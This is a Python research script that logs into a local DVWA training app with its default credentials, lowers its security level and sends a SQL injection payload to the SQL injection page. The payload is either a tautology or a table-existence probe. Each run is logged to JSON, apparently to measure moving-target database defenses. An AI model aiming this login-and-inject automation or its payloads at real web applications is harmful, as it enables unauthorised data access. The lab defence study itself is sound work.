
import argparse
import hashlib
import json
import os
import re
import time
from datetime import datetime, timezone

import requests
from bs4 import BeautifulSoup

parser = argparse.ArgumentParser()
parser.add_argument(
    "--defense",
    required=True,
    choices=["no_mtd", "time_based", "schema_mtd"],
)
parser.add_argument("--run", required=True, type=int)
parser.add_argument("--output-path")
parser.add_argument(
    "--query-mode",
    choices=["tautology", "table-dependent"],
    default="tautology",
)
parser.add_argument("--table-name")
args = parser.parse_args()

DEFENSE = args.defense
RUN_NUMBER = args.run

# Use the local browser-facing proxy, not the changing container IP.
BASE_URL = "http://127.0.0.1:4280"

if args.query_mode == "table-dependent":
    if not args.table_name or not re.fullmatch(r"(?:users|mtd_u_[a-f0-9]{16})", args.table_name):
        parser.error(
            "--table-name is required for table-dependent mode and must be a canonical "
            "users name or a generated mtd_u_<16 lowercase hex> identifier"
        )
    PAYLOAD = f"2' AND EXISTS (SELECT 1 FROM `{args.table_name}`) #"
    EXPECTED_NAMES = [("Gordon", "Brown")]
else:
    # A benign, repeatable SQLi control that does not name a table.
    PAYLOAD = "1' OR '1'='1' #"
    EXPECTED_NAMES = [
        ("Gordon", "Brown"),
        ("Pablo", "Picasso"),
        ("Bob", "Smith"),
    ]

success = False
elapsed = None
error = None
http_status = None
record_count = 0
attack_attempts = 0
attack_response_received = False
page_text = ""
request_events = []
start = time.monotonic()
started_at_utc = datetime.now(timezone.utc)

session = requests.Session()


def request(method, url, **kwargs):
    request_started = time.monotonic()
    event = {
        "method": method.upper(),
        "path": url.removeprefix(BASE_URL),
        "started_at_utc": datetime.now(timezone.utc).isoformat(),
    }
    if "params" in kwargs:
        event["query_parameters"] = kwargs["params"]
    if isinstance(kwargs.get("data"), dict):
        event["form_field_names"] = sorted(kwargs["data"])

    try:
        response = session.request(method, url, **kwargs)
    except requests.RequestException as exc:
        event["duration_seconds"] = round(time.monotonic() - request_started, 3)
        event["error"] = f"{type(exc).__name__}: {exc}"
        request_events.append(event)
        raise

    event["http_status"] = response.status_code
    event["response_bytes"] = len(response.content)
    event["response_sha256"] = hashlib.sha256(response.content).hexdigest()
    event["duration_seconds"] = round(time.monotonic() - request_started, 3)
    request_events.append(event)
    return response


try:
    # Load the login page and obtain its CSRF token.
    response = request("GET", f"{BASE_URL}/login.php", timeout=10)
    response.raise_for_status()

    soup = BeautifulSoup(response.text, "html.parser")
    token = soup.find("input", {"name": "user_token"})
    user_token = token.get("value", "") if token else ""

    # Log into the local DVWA installation.
    response = request(
        "POST",
        f"{BASE_URL}/login.php",
        data={
            "username": "admin",
            "password": "password",
            "Login": "Login",
            "user_token": user_token,
        },
        timeout=10,
    )
    response.raise_for_status()

    if "logout.php" not in response.text:
        raise RuntimeError(
            "Login could not be confirmed. Check DVWA credentials and session."
        )

    # Set this session to DVWA's Low security level.
    response = request("GET", f"{BASE_URL}/security.php", timeout=10)
    response.raise_for_status()
    soup = BeautifulSoup(response.text, "html.parser")
    token = soup.find("input", {"name": "user_token"})

    security_data = {
        "security": "low",
        "seclev_submit": "Submit",
    }
    if token:
        security_data["user_token"] = token.get("value", "")

    response = request(
        "POST",
        f"{BASE_URL}/security.php",
        data=security_data,
        timeout=10,
    )
    response.raise_for_status()

    # Access the SQL Injection training page.
    response = request(
        "GET",
        f"{BASE_URL}/vulnerabilities/sqli/",
        timeout=10,
    )
    response.raise_for_status()

    # Submit the same payload used for every run.
    attack_attempts = 1
    attack_response = request(
        "GET",
        f"{BASE_URL}/vulnerabilities/sqli/",
        params={"id": PAYLOAD, "Submit": "Submit"},
        timeout=10,
    )
    http_status = attack_response.status_code
    attack_response.raise_for_status()
    attack_response_received = True

    elapsed = round(time.monotonic() - start, 3)
    page_text = BeautifulSoup(
        attack_response.text, "html.parser"
    ).get_text(" ", strip=True)

    record_count = sum(
        first in page_text and last in page_text
        for first, last in EXPECTED_NAMES
    )
    success = record_count == len(EXPECTED_NAMES)

    print(f"Defense label: {DEFENSE}")
    print(f"Run: {RUN_NUMBER}")
    print(f"HTTP status: {http_status}")
    print(f"Expected sample names found: {record_count}/{len(EXPECTED_NAMES)}")
    print(f"SQLi test successful: {success}")
    print(f"Elapsed time: {elapsed} seconds")

except Exception as exc:
    elapsed = round(time.monotonic() - start, 3)
    error = f"{type(exc).__name__}: {exc}"
    print(f"Experiment error: {error}")

finally:
    session.close()

table_reference_error = (
    bool(re.search(r"(?:table .*? doesn't exist|table .*? does not exist|no such table)", page_text, re.I))
    if attack_response_received
    else None
)
if success:
    outcome_classification = "verified_success"
elif args.query_mode == "table-dependent" and table_reference_error:
    outcome_classification = "verified_table_reference_failure"
elif attack_response_received:
    outcome_classification = "no_expected_record_unconfirmed"
else:
    outcome_classification = "incomplete_no_payload_response"

result = {
    "experiment": "dvwa_sqli_scripted_preliminary",
    "attacker": "scripted",
    "autonomous_agent": False,
    "defense_label": DEFENSE,
    "run": RUN_NUMBER,
    "target_url": BASE_URL,
    "run_started_at_utc": started_at_utc.isoformat(),
    "success": success,
    "verified_success": success,
    "attack_attempts": attack_attempts,
    "query_mode": args.query_mode,
    "referenced_table": args.table_name if args.query_mode == "table-dependent" else None,
    "attack_payload": PAYLOAD,
    "expected_sample_names_found": record_count,
    "expected_sample_names_total": len(EXPECTED_NAMES),
    "table_reference_error": table_reference_error,
    "response_evidence_excerpt": page_text[:800] if attack_response_received else None,
    "outcome_classification": outcome_classification,
    "http_status": http_status,
    "elapsed_seconds": elapsed,
    "time_to_verified_success_seconds": elapsed if success else None,
    "time_to_verified_outcome_seconds": (
        elapsed if attack_response_received and (success or table_reference_error) else None
    ),
    "error": error,
    "request_events": request_events,
    "timestamp_utc": datetime.now(timezone.utc).isoformat(),
    "scope_note": (
        "One bounded scripted read-only SQLi request after login; this is not an "
        "autonomous LLM-agent experiment. Tautology mode is table-agnostic. "
        "Table-dependent mode checks only whether one expected sample row exists "
        "through a caller-supplied, allowlisted users table identifier."
    ),
}

project_root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if args.output_path:
    filepath = os.path.abspath(args.output_path)
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
else:
    results_dir = os.path.join(project_root, "results", "raw")
    os.makedirs(results_dir, exist_ok=True)
    filename = f"sqli_{DEFENSE}_run_{RUN_NUMBER}.json"
    filepath = os.path.join(results_dir, filename)

with open(filepath, "w", encoding="utf-8") as file:
    json.dump(result, file, indent=2)

print(f"Saved result: {filepath}")
